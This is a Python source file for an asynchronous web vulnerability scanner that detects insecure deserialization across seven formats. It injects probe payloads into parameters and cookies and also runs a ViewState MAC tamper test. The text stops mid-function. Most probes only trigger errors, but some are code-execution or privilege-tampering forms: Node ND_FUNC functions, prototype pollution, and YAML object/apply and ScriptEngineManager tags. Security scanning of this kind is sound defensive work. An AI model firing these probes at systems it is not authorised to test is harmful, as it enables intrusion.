"""
Deserialization Scanner v1.0 — Insecure Deserialization Detection

Features:
1. Java Serialization — detect rO0AB / aced0005 magic bytes, inject gadget probes
2. PHP Deserialization — detect O: object notation, inject stdClass + error triggers
3. Python Pickle — detect gASV base64 pickle, inject safe DNS/time probes
4. .NET ViewState — detect __VIEWSTATE, check MAC validation, tamper tolerance
5. Node.js serialize — detect node-serialize patterns, inject ND_FUNC payloads
6. YAML Deserialization — inject !!python/object/apply payloads on YAML endpoints
7. Ruby Marshal — detect \\x04\\x08 magic in cookies (base64-encoded)
8. Multi-injection-point — URL params, POST body, headers, cookies
9. Error-based heuristics — Java stack traces, PHP unserialize errors, timing diffs

Integrates with: WAFDetector, RecursiveCrawler, main_v3 pipeline
"""

import re
import asyncio
import aiohttp
import base64
import time
import struct
from typing import Dict, List, Optional, Tuple, Set
from dataclasses import dataclass, field
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse, quote, urljoin
from loguru import logger


# ──────────────────────────────────────────────────────────────────
# Data classes
# ──────────────────────────────────────────────────────────────────

@dataclass
class DeserResult:
    """Result of deserialization vulnerability testing."""
    url: str
    technique: str = ""          # java_serial, php_serial, python_pickle, dotnet_viewstate,
                                 # ruby_marshal, node_serialize, yaml_load
    injection_point: str = ""    # parameter, cookie, header, body
    payload_used: str = ""
    evidence: str = ""           # Response snippet showing deserialization evidence
    confidence: float = 0.0      # 0.0 - 1.0


# ──────────────────────────────────────────────────────────────────
# Detection signatures
# ──────────────────────────────────────────────────────────────────

# Java deserialization magic bytes (base64 of aced0005)
JAVA_SERIAL_B64_PREFIX = "rO0AB"
JAVA_SERIAL_HEX_MAGIC = "aced0005"

# Java error signatures indicating deserialization processing
JAVA_DESER_ERRORS: List[re.Pattern] = [
    re.compile(r'java\.io\.InvalidClassException', re.I),
    re.compile(r'java\.lang\.ClassNotFoundException', re.I),
    re.compile(r'java\.io\.StreamCorruptedException', re.I),
    re.compile(r'java\.io\.ObjectInputStream', re.I),
    re.compile(r'ClassCastException', re.I),
    re.compile(r'java\.io\.NotSerializableException', re.I),
    re.compile(r'java\.io\.EOFException', re.I),
    re.compile(r'org\.apache\.commons', re.I),
    re.compile(r'readObject\b', re.I),
    re.compile(r'ObjectInputStream\.read', re.I),
    re.compile(r'DeserializationException', re.I),
]

# PHP deserialization patterns
PHP_SERIAL_PATTERN = re.compile(r'[OaCsbi]:\d+:', re.I)  # O:4:"User", a:2:{...}, etc.
PHP_DESER_ERRORS: List[re.Pattern] = [
    re.compile(r'unserialize\(\)', re.I),
    re.compile(r'__wakeup', re.I),
    re.compile(r'__destruct', re.I),
    re.compile(r'allowed_classes', re.I),
    re.compile(r'Error at offset \d+ of \d+ bytes', re.I),
    re.compile(r'Notice.*unserialize', re.I),
    re.compile(r'Warning.*unserialize', re.I),
    re.compile(r'Fatal error.*unserialize', re.I),
]

# Python pickle base64 prefix (protocol 4: \x80\x04\x95)
PICKLE_B64_PREFIX = "gASV"
PICKLE_ERRORS: List[re.Pattern] = [
    re.compile(r'unpickl(?:e|ing)', re.I),
    re.compile(r'pickle\.loads', re.I),
    re.compile(r'_pickle\.UnpicklingError', re.I),
    re.compile(r'cPickle', re.I),
    re.compile(r'ModuleNotFoundError.*pickle', re.I),
]

# .NET ViewState patterns
VIEWSTATE_PATTERN = re.compile(r'__VIEWSTATE', re.I)
VIEWSTATE_GEN_PATTERN = re.compile(r'__VIEWSTATEGENERATOR', re.I)
VIEWSTATE_VALUE_PATTERN = re.compile(
    r'name="__VIEWSTATE"\s+(?:id="[^"]*"\s+)?value="([^"]*)"', re.I
)
VIEWSTATE_GEN_VALUE_PATTERN = re.compile(
    r'name="__VIEWSTATEGENERATOR"\s+(?:id="[^"]*"\s+)?value="([^"]*)"', re.I
)

# Node.js serialize patterns
NODE_SERIALIZE_PATTERN = re.compile(r'_\$\$ND_FUNC\$\$_', re.I)
NODE_DESER_ERRORS: List[re.Pattern] = [
    re.compile(r'node-serialize', re.I),
    re.compile(r'SyntaxError.*JSON', re.I),
    re.compile(r'serialize\.unserialize', re.I),
    re.compile(r'funcster', re.I),
]

# YAML deserialization patterns
YAML_CONTENT_TYPES = [
    "application/x-yaml",
    "application/yaml",
    "text/yaml",
    "text/x-yaml",
]
YAML_ERRORS: List[re.Pattern] = [
    re.compile(r'yaml\.(?:safe_load|load|unsafe_load|full_load)', re.I),
    re.compile(r'yaml\.constructor\.ConstructorError', re.I),
    re.compile(r'yaml\.scanner\.ScannerError', re.I),
    re.compile(r'Psych::DisallowedClass', re.I),
    re.compile(r'could not determine a constructor for the tag', re.I),
]

# Ruby Marshal magic (\x04\x08 base64 = "BAg")
RUBY_MARSHAL_B64_PREFIX = "BAg"
RUBY_MARSHAL_ERRORS: List[re.Pattern] = [
    re.compile(r'Marshal\.load', re.I),
    re.compile(r'TypeError.*Marshal', re.I),
    re.compile(r'ArgumentError.*marshal', re.I),
    re.compile(r'incompatible marshal file format', re.I),
]


# ──────────────────────────────────────────────────────────────────
# Payloads
# ──────────────────────────────────────────────────────────────────

def _java_serial_payloads() -> List[Tuple[str, str]]:
    """
    Return (name, base64_payload) tuples for Java deserialization probes.
    These are truncated / malformed gadgets designed to trigger error-based detection,
    NOT functional exploits.
    """
    # Minimal Java serialized object header (aced0005) + TC_OBJECT + invalid class desc
    # Will trigger StreamCorruptedException or ClassNotFoundException
    raw_header = bytes.fromhex("aced0005")

    # Probe 1: bare magic bytes — triggers StreamCorruptedException
    probe_bare = base64.b64encode(raw_header).decode()

    # Probe 2: magic + TC_OBJECT(0x73) + TC_CLASSDESC(0x72) + short class name
    # Fake class "ysoserial.Pwner" — triggers ClassNotFoundException
    fake_class = b"ysoserial.Pwner"
    probe_class = raw_header + b'\x73\x72' + struct.pack('>H', len(fake_class)) + fake_class
    probe_class_b64 = base64.b64encode(probe_class).decode()

    # Probe 3: CommonsBeanutils-like header
    fake_cb = b"org.apache.commons.beanutils.BeanComparator"
    probe_cb = raw_header + b'\x73\x72' + struct.pack('>H', len(fake_cb)) + fake_cb
    probe_cb_b64 = base64.b64encode(probe_cb).decode()

    # Probe 4: CommonsCollections-like header
    fake_cc = b"org.apache.commons.collections.functors.InvokerTransformer"
    probe_cc = raw_header + b'\x73\x72' + struct.pack('>H', len(fake_cc)) + fake_cc
    probe_cc_b64 = base64.b64encode(probe_cc).decode()

    # Probe 5: URLDNS gadget header
    fake_dns = b"java.net.URL"
    probe_dns = raw_header + b'\x73\x72' + struct.pack('>H', len(fake_dns)) + fake_dns
    probe_dns_b64 = base64.b64encode(probe_dns).decode()

    return [
        ("java_bare_magic", probe_bare),
        ("java_fake_class", probe_class_b64),
        ("java_commons_beanutils", probe_cb_b64),
        ("java_commons_collections", probe_cc_b64),
        ("java_urldns", probe_dns_b64),
    ]


def _php_serial_payloads() -> List[Tuple[str, str]]:
    """Return (name, payload_string) for PHP deserialization probes."""
    return [
        ("php_stdclass", 'O:8:"stdClass":0:{}'),
        ("php_stdclass_props", 'O:8:"stdClass":1:{s:1:"a";s:4:"test";}'),
        # Trigger __wakeup via a fake class
        ("php_wakeup_probe", 'O:14:"__PHP_Deser_Pr":0:{}'),
        # Array with nested object
        ("php_array_obj", 'a:1:{i:0;O:8:"stdClass":0:{}}'),
        # Boolean/type juggling
        ("php_bool_true", "b:1;"),
        # Intentionally malformed to trigger unserialize() error
        ("php_malformed", "O:9999:{}"),
        # Null byte injection
        ("php_null_class", 'O:4:"Test":1:{s:1:"x";N;}'),
    ]


def _pickle_payloads() -> List[Tuple[str, str]]:
    """
    Return (name, base64_payload) for Python pickle probes.
    Safe detection probes — no RCE, just trigger unpickling errors or timing.
    """
    # Protocol 4 minimal: an empty dict
    # \x80\x04\x95\x05\x00\x00\x00\x00\x00\x00\x00}\x94.
    empty_dict = b'\x80\x04\x95\x05\x00\x00\x00\x00\x00\x00\x00}\x94.'
    probe_dict_b64 = base64.b64encode(empty_dict).decode()

    # Protocol 2 minimal: empty tuple
    empty_tuple_p2 = b'\x80\x02).'
    probe_tuple_b64 = base64.b64encode(empty_tuple_p2).decode()

    # Invalid pickle (truncated) — triggers UnpicklingError
    invalid_pickle = b'\x80\x04\x95\xff\xff'
    probe_invalid_b64 = base64.b64encode(invalid_pickle).decode()

    # Protocol 0: string "probe"
    p0_string = b"S'deser_probe_token'\np0\n."
    probe_p0_b64 = base64.b64encode(p0_string).decode()

    # Malformed opcode to trigger error
    bad_opcode = b'\x80\x04\x95\x00\x00\x00\x00\x00\x00\x00\x00\xff.'
    probe_bad_b64 = base64.b64encode(bad_opcode).decode()

    return [
        ("pickle_empty_dict", probe_dict_b64),
        ("pickle_empty_tuple", probe_tuple_b64),
        ("pickle_invalid", probe_invalid_b64),
        ("pickle_p0_string", probe_p0_b64),
        ("pickle_bad_opcode", probe_bad_b64),
    ]


def _node_serialize_payloads() -> List[Tuple[str, str]]:
    """Return (name, payload_string) for Node.js serialize probes."""
    return [
        # ND_FUNC detection — simple function that returns a number
        ("node_nd_func_basic", '{"rce":"_$$ND_FUNC$$_function(){return 1}()"}'),
        # Nested ND_FUNC
        ("node_nd_func_nested", '{"a":{"b":"_$$ND_FUNC$$_function(){return 2}()"}}'),
        # JSON with prototype pollution hint
        ("node_proto_probe", '{"__proto__":{"isAdmin":true}}'),
        # funcster pattern
        ("node_funcster", '{"type":"Function","args":"","body":"return 1"}'),
    ]


def _yaml_payloads() -> List[Tuple[str, str]]:
    """Return (name, payload_string) for YAML deserialization probes."""
    return [
        # Python-specific YAML gadgets (PyYAML)
        ("yaml_python_apply", "!!python/object/apply:builtins.int [42]"),
        ("yaml_python_name", "!!python/name:builtins.True ''"),
        ("yaml_python_tuple", "!!python/tuple [1, 2, 3]"),
        # Ruby-specific YAML (Psych)
        ("yaml_ruby_erb", "--- !ruby/object:Gem::Installer\ni: x"),
        ("yaml_ruby_hash", "--- !ruby/hash:ActionController::Routing::RouteSet::NamedRouteCollection\n? x\n: x"),
        # Java SnakeYAML
        ("yaml_java_url", '!!javax.script.ScriptEngineManager [\n  !!java.net.URLClassLoader [[\n    !!java.net.URL ["http://127.0.0.1/"]\n  ]]\n]'),
        # Generic tag injection — triggers constructor errors
        ("yaml_generic_tag", "!!map {test: value}"),
        # Null/merge override
        ("yaml_merge_override", "<<: {admin: true}"),
    ]


def _ruby_marshal_payloads() -> List[Tuple[str, str]]:
    """
    Return (name, base64_payload) for Ruby Marshal probes.
    Minimal Marshal.dump structures to trigger error or detect processing.
    """
    # Ruby Marshal version 4.8 (\x04\x08)
    # Marshal.dump(nil) = \x04\x080 (nil)
    probe_nil = base64.b64encode(b'\x04\x080').decode()

    # Marshal.dump(true)
    probe_true = base64.b64encode(b'\x04\x08T').decode()

    # Marshal.dump(42) = \x04\x08i/ (Fixnum 42)
    probe_int = base64.b64encode(b'\x04\x08i/').decode()

    # Marshal.dump("probe") — approximate encoding
    probe_str_raw = b'\x04\x08I"\nprobe\x06:\x06ET'
    probe_str = base64.b64encode(probe_str_raw).decode()

    # Invalid/truncated Marshal — triggers ArgumentError
    probe_invalid = base64.b64encode(b'\x04\x08\xff\xff\xff').decode()

    return [
        ("ruby_marshal_nil", probe_nil),
        ("ruby_marshal_true", probe_true),
        ("ruby_marshal_int", probe_int),
        ("ruby_marshal_string", probe_str),
        ("ruby_marshal_invalid", probe_invalid),
    ]


# ──────────────────────────────────────────────────────────────────
# Scanner
# ──────────────────────────────────────────────────────────────────

class DeserScanner:
    """Insecure deserialization vulnerability scanner."""

    def __init__(self, timeout: int = 15, proxy: Optional[str] = None):
        self.timeout = aiohttp.ClientTimeout(total=timeout)
        self.proxy = proxy
        self.semaphore = asyncio.Semaphore(5)
        self._user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0",
            "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 Safari/17.0",
        ]

    async def scan(self, url: str, session: aiohttp.ClientSession) -> List[DeserResult]:
        """
        Run all deserialization checks against a URL.

        Returns a list of DeserResult for each finding.
        """
        results: List[DeserResult] = []
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)

        logger.info(f"[DESER] Scanning {url}")

        # Gather tasks for all detection techniques
        tasks = [
            self._check_java_serial(url, session, params, results),
            self._check_php_serial(url, session, params, results),
            self._check_python_pickle(url, session, params, results),
            self._check_dotnet_viewstate(url, session, results),
            self._check_node_serialize(url, session, params, results),
            self._check_yaml_deser(url, session, params, results),
            self._check_ruby_marshal(url, session, params, results),
            self._check_php_phar(url, session, params, results),
            self._check_dotnet_json(url, session, params, results),
            self._check_java_xstream(url, session, params, results),
        ]

        await asyncio.gather(*tasks, return_exceptions=True)

        if results:
            logger.success(f"[DESER] Found {len(results)} deserialization issue(s) on {url}")
        else:
            logger.debug(f"[DESER] No deserialization issues on {url}")

        return results

    # ──────────────────────────────────────────────────────────────
    # Helpers
    # ──────────────────────────────────────────────────────────────

    def _random_ua(self) -> str:
        import random as _r
        return _r.choice(self._user_agents)

    def _base_headers(self) -> Dict[str, str]:
        return {
            "User-Agent": self._random_ua(),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
        }

    async def _safe_request(
        self,
        session: aiohttp.ClientSession,
        method: str,
        url: str,
        *,
        headers: Optional[Dict[str, str]] = None,
        data: Optional[str] = None,
        params: Optional[Dict[str, str]] = None,
        cookies: Optional[Dict[str, str]] = None,
    ) -> Optional[Tuple[str, int, float]]:
        """
        Perform an HTTP request with semaphore, timeout, and error handling.

        Returns (response_text, status_code, elapsed_seconds) or None on failure.
        """
        async with self.semaphore:
            req_headers = self._base_headers()
            if headers:
                req_headers.update(headers)

            start = time.monotonic()
            try:
                async with session.request(
                    method,
                    url,
                    headers=req_headers,
                    data=data,
                    params=params,
                    cookies=cookies,
                    timeout=self.timeout,
                    proxy=self.proxy,
                    ssl=False,
                    allow_redirects=True,
                    max_redirects=3,
                ) as resp:
                    body = await resp.text(errors="replace")
                    elapsed = time.monotonic() - start
                    return (body, resp.status, elapsed)
            except asyncio.TimeoutError:
                elapsed = time.monotonic() - start
                logger.debug(f"[DESER] Timeout ({elapsed:.1f}s) for {method} {url}")
                return None
            except aiohttp.ClientError as exc:
                logger.debug(f"[DESER] Request error for {url}: {exc}")
                return None
            except Exception as exc:
                logger.debug(f"[DESER] Unexpected error for {url}: {exc}")
                return None

    def _build_url_with_param(
        self, url: str, param: str, value: str, params: Dict[str, List[str]]
    ) -> str:
        """Rebuild URL replacing one parameter's value."""
        parsed = urlparse(url)
        new_params = {k: v[0] if len(v) == 1 else v for k, v in params.items()}
        new_params[param] = value
        new_query = urlencode(new_params, doseq=True)
        return urlunparse(parsed._replace(query=new_query))

    def _match_patterns(self, text: str, patterns: List[re.Pattern]) -> List[str]:
        """Return list of matched pattern strings in text."""
        matched = []
        for pat in patterns:
            m = pat.search(text)
            if m:
                matched.append(m.group(0))
        return matched

    def _extract_evidence(self, text: str, pattern: re.Pattern, context: int = 120) -> str:
        """Extract a snippet around the first match of pattern in text."""
        m = pattern.search(text)
        if not m:
            return ""
        start = max(0, m.start() - context // 2)
        end = min(len(text), m.end() + context // 2)
        snippet = text[start:end].strip()
        return snippet[:500]  # cap length

    # ──────────────────────────────────────────────────────────────
    # 1. Java Serialization
    # ──────────────────────────────────────────────────────────────

    async def _check_java_serial(
        self,
        url: str,
        session: aiohttp.ClientSession,
        params: Dict[str, List[str]],
        results: List[DeserResult],
    ) -> None:
        """Detect Java deserialization in parameters, cookies, and headers."""
        try:
            # Phase 1: passive detection — check if any param/cookie already has Java serial data
            await self._java_passive_detect(url, session, params, results)
            # Phase 2: active injection into parameters
            await self._java_inject_params(url, session, params, results)
            # Phase 3: active injection into cookies
            await self._java_inject_cookies(url, session, results)
        except Exception as exc:
            logger.debug(f"[DESER][Java] Error scanning {url}: {exc}")

    async def _java_passive_detect(
        self,
        url: str,
        session: aiohttp.ClientSession,
        params: Dict[str, List[str]],
        results: List[DeserResult],
    ) -> None:
        """Check if existing param values contain Java serialized data."""
        for pname, pvals in params.items():
            for val in pvals:
                if val.startswith(JAVA_SERIAL_B64_PREFIX):
                    results.append(DeserResult(
                        url=url,
                        technique="java_serial",
                        injection_point="parameter",
                        payload_used=f"(passive) param '{pname}' contains rO0AB prefix",
                        evidence=f"Parameter '{pname}' value starts with Java serialization magic bytes (base64)",
                        confidence=0.85,
                    ))
                    logger.warning(f"[DESER][Java] Passive: param '{pname}' has Java serial data @ {url}")

        # Check response body for Java serial artifacts
        resp = await self._safe_request(session, "GET", url)
        if resp:
            body, status, _ = resp
            if JAVA_SERIAL_B64_PREFIX in body or JAVA_SERIAL_HEX_MAGIC in body.lower():
                results.append(DeserResult(
                    url=url,
                    technique="java_serial",
                    injection_point="body",
                    payload_used="(passive) response body contains Java serial magic",
                    evidence=body[:300] if len(body) < 500 else "Response body contains aced0005 / rO0AB magic bytes",
                    confidence=0.6,
                ))

    async def _java_inject_params(
        self,
        url: str,
        session: aiohttp.ClientSession,
        params: Dict[str, List[str]],
        results: List[DeserResult],
    ) -> None:
        """Inject Java serial probes into URL parameters."""
        if not params:
            return

        payloads = _java_serial_payloads()
        for pname in params:
            for payload_name, payload_b64 in payloads:
                test_url = self._build_url_with_param(url, pname, payload_b64, params)
                resp = await self._safe_request(session, "GET", test_url)
                if not resp:
                    continue

                body, status, elapsed = resp
                matches = self._match_patterns(body, JAVA_DESER_ERRORS)
                if matches:
                    evidence_pat = next(
                        (p for p in JAVA_DESER_ERRORS if p.search(body)),
                        JAVA_DESER_ERRORS[0],
                    )
                    results.append(DeserResult(
                        url=url,
                        technique="java_serial",
                        injection_point="parameter",
                        payload_used=f"param '{pname}' = {payload_name} ({payload_b64[:40]}...)",
                        evidence=self._extract_evidence(body, evidence_pat),
                        confidence=min(0.5 + 0.15 * len(matches), 0.95),
                    ))
                    logger.warning(
                        f"[DESER][Java] Param '{pname}' triggered {len(matches)} "
                        f"error(s) with {payload_name} @ {url}"
                    )
                    break  # one finding per param is enough

    async def _java_inject_cookies(
        self,
        url: str,
        session: aiohttp.ClientSession,
        results: List[DeserResult],
    ) -> None:
        """Inject Java serial probes into cookies."""
        # First get baseline cookies
        resp = await self._safe_request(session, "GET", url)
        if not resp:
            return

        # Try injecting into common session-like cookie names
        cookie_names = ["JSESSIONID", "session", "token", "data", "viewstate"]
        payloads = _java_serial_payloads()[:2]  # limit for cookies

        for cname in cookie_names:
            for payload_name, payload_b64 in payloads:
                resp2 = await self._safe_request(
                    session, "GET", url,
                    cookies={cname: payload_b64},
                )
                if not resp2:
                    continue

                body2, status2, _ = resp2
                matches = self._match_patterns(body2, JAVA_DESER_ERRORS)
                if matches:
                    evidence_pat = next(
                        (p for p in JAVA_DESER_ERRORS if p.search(body2)),
                        JAVA_DESER_ERRORS[0],
                    )
                    results.append(DeserResult(
                        url=url,
                        technique="java_serial",
                        injection_point="cookie",
                        payload_used=f"cookie '{cname}' = {payload_name}",
                        evidence=self._extract_evidence(body2, evidence_pat),
                        confidence=min(0.5 + 0.15 * len(matches), 0.95),
                    ))
                    logger.warning(f"[DESER][Java] Cookie '{cname}' vulnerable @ {url}")
                    break

    # ──────────────────────────────────────────────────────────────
    # 2. PHP Deserialization
    # ──────────────────────────────────────────────────────────────

    async def _check_php_serial(
        self,
        url: str,
        session: aiohttp.ClientSession,
        params: Dict[str, List[str]],
        results: List[DeserResult],
    ) -> None:
        """Detect PHP deserialization vulnerabilities."""
        try:
            # Passive: check for O: patterns in existing param values
            for pname, pvals in params.items():
                for val in pvals:
                    if PHP_SERIAL_PATTERN.search(val):
                        results.append(DeserResult(
                            url=url,
                            technique="php_serial",
                            injection_point="parameter",
                            payload_used=f"(passive) param '{pname}' contains PHP serialized object notation",
                            evidence=f"Value: {val[:200]}",
                            confidence=0.80,
                        ))
                        logger.warning(f"[DESER][PHP] Passive: param '{pname}' looks serialized @ {url}")

            # Active injection into params
            payloads = _php_serial_payloads()
            for pname in params:
                for payload_name, payload_str in payloads:
                    test_url = self._build_url_with_param(url, pname, payload_str, params)
                    resp = await self._safe_request(session, "GET", test_url)
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, PHP_DESER_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in PHP_DESER_ERRORS if p.search(body)),
                            PHP_DESER_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="php_serial",
                            injection_point="parameter",
                            payload_used=f"param '{pname}' = {payload_name}: {payload_str[:80]}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.5 + 0.15 * len(matches), 0.95),
                        ))
                        logger.warning(
                            f"[DESER][PHP] Param '{pname}' triggered {len(matches)} "
                            f"error(s) with {payload_name} @ {url}"
                        )
                        break

            # Also test via POST with Content-Type: application/x-www-form-urlencoded
            if params:
                first_param = next(iter(params))
                for payload_name, payload_str in payloads[:3]:
                    post_data = urlencode({first_param: payload_str})
                    resp = await self._safe_request(
                        session, "POST", url,
                        data=post_data,
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                    )
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, PHP_DESER_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in PHP_DESER_ERRORS if p.search(body)),
                            PHP_DESER_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="php_serial",
                            injection_point="body",
                            payload_used=f"POST param '{first_param}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.5 + 0.15 * len(matches), 0.90),
                        ))
                        break

        except Exception as exc:
            logger.debug(f"[DESER][PHP] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────
    # 3. Python Pickle
    # ──────────────────────────────────────────────────────────────

    async def _check_python_pickle(
        self,
        url: str,
        session: aiohttp.ClientSession,
        params: Dict[str, List[str]],
        results: List[DeserResult],
    ) -> None:
        """Detect Python pickle deserialization vulnerabilities."""
        try:
            # Passive: check if existing values look like base64 pickle
            for pname, pvals in params.items():
                for val in pvals:
                    if val.startswith(PICKLE_B64_PREFIX):
                        results.append(DeserResult(
                            url=url,
                            technique="python_pickle",
                            injection_point="parameter",
                            payload_used=f"(passive) param '{pname}' contains pickle prefix gASV",
                            evidence="Parameter value starts with Python pickle protocol 4 magic",
                            confidence=0.80,
                        ))
                        logger.warning(f"[DESER][Pickle] Passive: param '{pname}' @ {url}")

            # Active: inject pickle probes
            payloads = _pickle_payloads()

            # Get baseline response for timing comparison
            baseline = await self._safe_request(session, "GET", url)
            baseline_time = baseline[2] if baseline else 1.0

            for pname in params:
                for payload_name, payload_b64 in payloads:
                    test_url = self._build_url_with_param(url, pname, payload_b64, params)
                    resp = await self._safe_request(session, "GET", test_url)
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, PICKLE_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in PICKLE_ERRORS if p.search(body)),
                            PICKLE_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="python_pickle",
                            injection_point="parameter",
                            payload_used=f"param '{pname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.55 + 0.15 * len(matches), 0.95),
                        ))
                        logger.warning(f"[DESER][Pickle] Param '{pname}' error-detected with {payload_name} @ {url}")
                        break

            # Cookie injection for pickle (Flask session cookies often use pickle)
            cookie_names = ["session", "data", "user", "token", "state"]
            for cname in cookie_names:
                for payload_name, payload_b64 in payloads[:2]:
                    resp = await self._safe_request(
                        session, "GET", url,
                        cookies={cname: payload_b64},
                    )
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, PICKLE_ERRORS)
                    if matches:
                        evidence_pat = next(
                            (p for p in PICKLE_ERRORS if p.search(body)),
                            PICKLE_ERRORS[0],
                        )
                        results.append(DeserResult(
                            url=url,
                            technique="python_pickle",
                            injection_point="cookie",
                            payload_used=f"cookie '{cname}' = {payload_name}",
                            evidence=self._extract_evidence(body, evidence_pat),
                            confidence=min(0.55 + 0.15 * len(matches), 0.90),
                        ))
                        logger.warning(f"[DESER][Pickle] Cookie '{cname}' vulnerable @ {url}")
                        break

        except Exception as exc:
            logger.debug(f"[DESER][Pickle] Error scanning {url}: {exc}")

    # ──────────────────────────────────────────────────────────────
    # 4. .NET ViewState
    # ──────────────────────────────────────────────────────────────

    async def _check_dotnet_viewstate(
        self,
        url: str,
        session: aiohttp.ClientSession,
        results: List[DeserResult],
    ) -> None:
        """Detect insecure .NET ViewState deserialization."""
        try:
            resp = await self._safe_request(session, "GET", url)
            if not resp:
                return

            body, status, _ = resp

            # Check for __VIEWSTATE presence
            vs_match = VIEWSTATE_VALUE_PATTERN.search(body)
            if not vs_match:
                return

            viewstate_value = vs_match.group(1)
            has_generator = bool(VIEWSTATE_GEN_PATTERN.search(body))

            logger.info(f"[DESER][ViewState] Found __VIEWSTATE on {url}")

            # Check if ViewState MAC is disabled by tampering with the value
            # If the app accepts a modified ViewState without error, MAC is likely disabled
            tampered_vs = self._tamper_viewstate(viewstate_value)
            if not tampered_vs:
                return

            # Build POST data with tampered ViewState
            # Extract form action if available
            form_action = url
            action_match = re.search(r'<form[^>]*action="([^"]*)"', body, re.I)
            if action_match:
                form_action = urljoin(url, action_match.group(1))

            post_parts: Dict[str, str] = {"__VIEWSTATE": tampered_vs}
            gen_match = VIEWSTATE_GEN_VALUE_PATTERN.search(body)
            if gen_match:
                post_parts["__VIEWSTATEGENERATOR"] = gen_match.group(1)

            # Extract __EVENTVALIDATION if present
            ev_match = re.search(
                r'name="__EVENTVALIDATION"\s+(?:id="[^"]*"\s+)?value="([^"]*)"',
                body, re.I,
            )
            if ev_match:
                post_parts["__EVENTVALIDATION"] = ev_match.group(1)

            post_data = urlencode(post_parts)
            tamper_resp = await self._safe_request(
                session, "POST", form_action,
                data=post_data,
                headers={"Content-Type": "application/x-www-form-urlencoded"},
            )

            if tamper_resp:
                tamper_body, tamper_status, _ = tamper_resp

                # If no error on tampered ViewState, MAC validation may be off
                mac_errors = [
                    re.compile(r'viewstate MAC', re.I),
                    re.compile(r'validation of viewstate MAC', re.I),
                    re.compile(r'System\.Web\.HttpException', re.I),
                    re.compile(r'Invalid ViewState', re.I),
                    re.compile(r'viewstateuserkey', re.I),
                ]
                has_mac_error = any(p.search(tamper_body) for p in mac_errors)

                if not has_mac_error and tamper_status < 500:
                    # ViewState accepted without MAC validation — dangerous
                    results.append(DeserResult(
                        url=url,
                        technique="dotnet_viewstate",
                        injection_point="parameter",
                        payload_used=f"Tampered __VIEWSTATE accepted (status {tamper_status})",
                        evidence=(
                            f"__VIEWSTATE found (len={len(viewstate_value)}), "
                            f"generator={'yes' if has_generator else 'no'}, "
                            f"tampered ViewState accepted without MAC error"
                        ),
                        confidence=0.80,
                    ))
                    logger.warning(f"[DESER][ViewState] MAC validation likely disabled @ {url}")
                elif has_mac_error:
                    # MAC is enabled but ViewState is present — lower confidence info
                    results.append(DeserResult(
                        url=url,
                        technique="dotnet_viewstate",
                        injection_point="parameter",
                        payload_used="ViewState MAC tamper test",
                        evidence=(
                            f"__VIEWSTATE present (len={len(viewstate_value)}), "
                            f"MAC validation appears enabled (tamper rejected)"
                        ),
                        confidence=0.20,
                    ))
                else:
                    # Server returned 500 — might still be processing the serialized data
                    results.append(DeserResult(
                        url=url,
                        technique="dotnet_viewstate",
                        injection_point="parameter",
                        payload_used="ViewState tamper -> 500 error",
                        evidence=(
                            f"__VIEWSTATE present, tampered value caused HTTP 500. "
                            f"Server may be deserializing ViewState (error-based hint)."
                        ),
                        confidence=0.50,
                    ))

        except Exception as exc:
            logger.debug(f"[DESER][ViewState] Error scanning {url}: {exc}")

    def _tamper_viewstate(self, viewstate: str) -> Optional[str]:
        """Tamper with a ViewState value by flipping bytes in the decoded data."""
        try:
            raw = base64.b64decode(viewstate)
            if len(raw) < 4:
                return None
            # Flip a few bytes near the end (where MAC would be) to test validation
            tampered = bytearray(raw)
            for i in range(max(0, len(tampered) - 20), len(tampered)):
                tampered[i] ^= 0xFF
            return base64.b64encode(bytes(tampered)).decode()
        except Exception:
            # If it's not valid base64, try URL-safe base64
            try:
                raw = base64.urlsafe_b64decode(viewstate + "==")
                tampered = bytearray(raw)
                for i in range(max(0, len(tampered) - 20), len(tampered)):
                    tampered[i] ^= 0xFF
                return base64.urlsafe_b64encode(bytes(tampered)).decode()
            except Exception:
                return None

    # ──────────────────────────────────────────────────────────────
    # 5. Node.js serialize
    # ──────────────────────────────────────────────────────────────

    async def _check_node_serialize(
        self,
        url: str,
        session: aiohttp.ClientSession,
        params: Dict[str, List[str]],
        results: List[DeserResult],
    ) -> None:
        """Detect Node.js deserialization (node-serialize / funcster)."""
        try:
            # Passive: check existing params for ND_FUNC pattern
            for pname, pvals in params.items():
                for val in pvals:
                    if NODE_SERIALIZE_PATTERN.search(val):
                        results.append(DeserResult(
                            url=url,
                            technique="node_serialize",
                            injection_point="parameter",
                            payload_used=f"(passive) param '{pname}' contains ND_FUNC pattern",
                            evidence=f"Value: {val[:200]}",
                            confidence=0.90,
                        ))

            # Active injection into params
            payloads = _node_serialize_payloads()
            for pname in params:
                for payload_name, payload_str in payloads:
                    test_url = self._build_url_with_param(url, pname, payload_str, params)
                    resp = await self._safe_request(session, "GET", test_url)
                    if not resp:
                        continue

                    body, status, elapsed = resp
                    matches = self._match_patterns(body, NODE_DESER_ERRORS)
                    if matches:
                        evidence_pat = next(
